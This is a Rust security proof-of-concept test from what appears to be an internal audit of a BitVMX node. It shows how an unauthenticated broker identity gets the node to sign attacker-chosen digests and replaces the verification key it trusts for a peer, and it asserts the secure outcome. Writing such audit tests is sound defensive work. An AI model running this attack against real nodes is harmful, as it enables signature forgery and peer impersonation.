//! Security PoCs for the integration audit (see SECURITY_FINDINGS.md at the repo root).
//!
//! These tests describe working attacks against the node. Keep them off public branches
//! until the fixes land.
//!
//! The test asserts the SECURE behaviour, so it FAILS while the finding is present.
//! It needs a regtest bitcoind on 127.0.0.1:18443 (user `foo`, password
//! `rpcpassword`), the same node the `op_1` config points at. It does not start Docker:
//!
//!   cargo test --release --test security_poc -- --ignored --test-threads=1 --nocapture

#[path = "../common/mod.rs"]
mod common;

use anyhow::Result;
use bitcoin::secp256k1::{ecdsa::RecoverableSignature, ecdsa::RecoveryId, Message, Secp256k1};
use bitvmx_broker::{
    identification::allow_list::AllowList,
    rpc::{tls_helper::Cert, BrokerConfig},
    RemoteChannel,
};
use bitvmx_client::{
    bitvmx::{BitVMX, TickOutcome},
    config::Config,
    program::variables::{Globals, VariableTypes},
    signature_verifier::OperatorVerificationStore,
    types::{IncomingBitVMXApiMessages, OutgoingBitVMXApiMessages},
};
use rsa::pkcs8::{EncodePrivateKey, EncodePublicKey, LineEnding};
use std::time::{Duration, Instant};
use uuid::Uuid;

/// Same value as the private `GLOBAL_VERIFICATIONS_KEYS_UUID` in signature_verifier.rs.
const GLOBAL_VERIFICATIONS_KEYS_UUID: Uuid = Uuid::from_u128(0xfeedfeedfeedfeedfeedfeedfeedfeed);

/// A fresh RSA identity that appears in no config, allow list or routing table.
fn fresh_rsa_pem() -> Result<(String, String)> {
    let mut rng = bitcoin::secp256k1::rand::thread_rng();
    let key = rsa::RsaPrivateKey::new(&mut rng, 2048)?;
    let privk = key.to_pkcs8_pem(LineEnding::LF)?.to_string();
    let pubk = key.to_public_key().to_public_key_pem(LineEnding::LF)?;
    Ok((privk, pubk))
}

/// Starts op_1 on fresh storage and ticks it until it has caught up with the chain.
fn start_node() -> Result<BitVMX> {
    common::config_trace();
    let (mut bitvmx, _addr, _l2, _disp) = common::init_bitvmx_with_config("op_1", false, true, |_| {})?;
    let deadline = Instant::now() + Duration::from_secs(120);
    loop {
        match bitvmx.tick()? {
            TickOutcome::CaughtUp | TickOutcome::Operating => break,
            TickOutcome::Syncing => {}
            TickOutcome::Stopping => anyhow::bail!("node stopped before any attack"),
        }
        anyhow::ensure!(Instant::now() < deadline, "node did not sync");
        std::thread::sleep(Duration::from_millis(20));
    }
    // A few clean ticks: the node is healthy before the attack.
    for _ in 0..20 {
        assert_ne!(bitvmx.tick()?, TickOutcome::Stopping, "control: healthy node stopped");
        std::thread::sleep(Duration::from_millis(10));
    }
    Ok(bitvmx)
}

/// SEC-03: any identity that can reach the broker port drives the API: here it obtains an
/// ECDSA signature over an arbitrary digest from a node-owned key, and overwrites the comms
/// verification key the node trusts for a peer.
#[test]
#[ignore]
fn poc_sec_03_unauthenticated_api_signing_oracle_and_key_injection() -> Result<()> {
    let mut bitvmx = start_node()?;
    let op1 = Config::new(Some("config/op_1.yaml".to_string()))?;
    let (privk, attacker_rsa_pub) = fresh_rsa_pem()?;
    let allow_all = AllowList::new();
    allow_all.lock().unwrap().set_allow_all(true);
    let outsider = RemoteChannel::new(
        &BrokerConfig::new(op1.broker.port, None, Some(op1.broker.settings.clone())),
        Cert::new_with_privk(&privk)?,
        Some(0),
        allow_all,
        op1.broker.get_pubk_hash()?,
    )?;
    let me = Cert::new_with_privk(&privk)?.get_pubk_hash();
    assert_ne!(me, op1.components.l2.pubkey_hash, "precondition: the attacker is not L2");
    println!("SEC-03: API caller identity {me} (not l2, not a configured component)");

    let to = bitvmx.get_components_config().bitvmx.clone();
    let ask = |bitvmx: &mut BitVMX, msg: IncomingBitVMXApiMessages| -> Result<Option<OutgoingBitVMXApiMessages>> {
        outsider.send(&to, msg.to_string()?)?;
        let deadline = Instant::now() + Duration::from_secs(20);
        while Instant::now() < deadline {
            let _ = bitvmx.tick()?;
            if let Some((reply, _)) = outsider.recv()? {
                return Ok(Some(OutgoingBitVMXApiMessages::from_string(&reply)?));
            }
            std::thread::sleep(Duration::from_millis(10));
        }
        Ok(None)
    };

    // 1. Ask the node for a fresh key it owns, then 2. have it sign 32 bytes we chose.
    let pubkey = match ask(&mut bitvmx, IncomingBitVMXApiMessages::GetPubKey(Uuid::new_v4(), true))? {
        Some(OutgoingBitVMXApiMessages::PubKey(_, pk)) => pk,
        other => anyhow::bail!("unexpected reply to GetPubKey: {other:?}"),
    };
    let digest = [0x42u8; 32];
    let signed = ask(
        &mut bitvmx,
        IncomingBitVMXApiMessages::SignMessage(Uuid::new_v4(), digest.to_vec(), pubkey),
    )?;
    let oracle_worked = match &signed {
        Some(OutgoingBitVMXApiMessages::SignedMessage(_, r, s, v)) => {
            let mut rs = [0u8; 64];
            rs[..32].copy_from_slice(r);
            rs[32..].copy_from_slice(s);
            let sig = RecoverableSignature::from_compact(&rs, RecoveryId::from_i32(*v as i32)?)?;
            let recovered = Secp256k1::new().recover_ecdsa(&Message::from_digest(digest), &sig)?;
            println!("SEC-03: node key {pubkey} signed attacker digest; recovers to node key: {}", recovered == pubkey.inner);
            recovered == pubkey.inner
        }
        other => {
            println!("SEC-03: SignMessage reply: {other:?}");
            false
        }
    };

    // 3. Overwrite the comms verification key the node trusts for a peer (op_2).
    let op2 = Config::new(Some("config/op_2.yaml".to_string()))?;
    let op2_hash = Cert::new_with_privk(&bitvmx_settings::settings::decrypt_or_read_file(&op2.comms.priv_key)?)?.get_pubk_hash();
    outsider.send(
        &to,
        IncomingBitVMXApiMessages::SetVar(
            GLOBAL_VERIFICATIONS_KEYS_UUID,
            format!("operator_verification_key_{op2_hash}"),
            VariableTypes::String(attacker_rsa_pub.clone()),
        )
        .to_string()?,
    )?;
    for _ in 0..200 {
        let _ = bitvmx.tick()?;
        std::thread::sleep(Duration::from_millis(10));
    }
    let trusted = OperatorVerificationStore::get(&Globals::new(bitvmx.get_store()), &op2_hash)?;
    let injected = trusted.as_deref() == Some(attacker_rsa_pub.as_str());
    println!("SEC-03: node now verifies messages from op_2 ({op2_hash}) with the attacker's RSA key: {injected}");

    let _ = bitvmx.shutdown();
    assert!(
        !oracle_worked && !injected,
        "SECURE BEHAVIOUR: an unknown broker identity must not be able to obtain signatures \
         from node keys or replace a peer's verification key (oracle={oracle_worked}, injected={injected})"
    );
    Ok(())
}
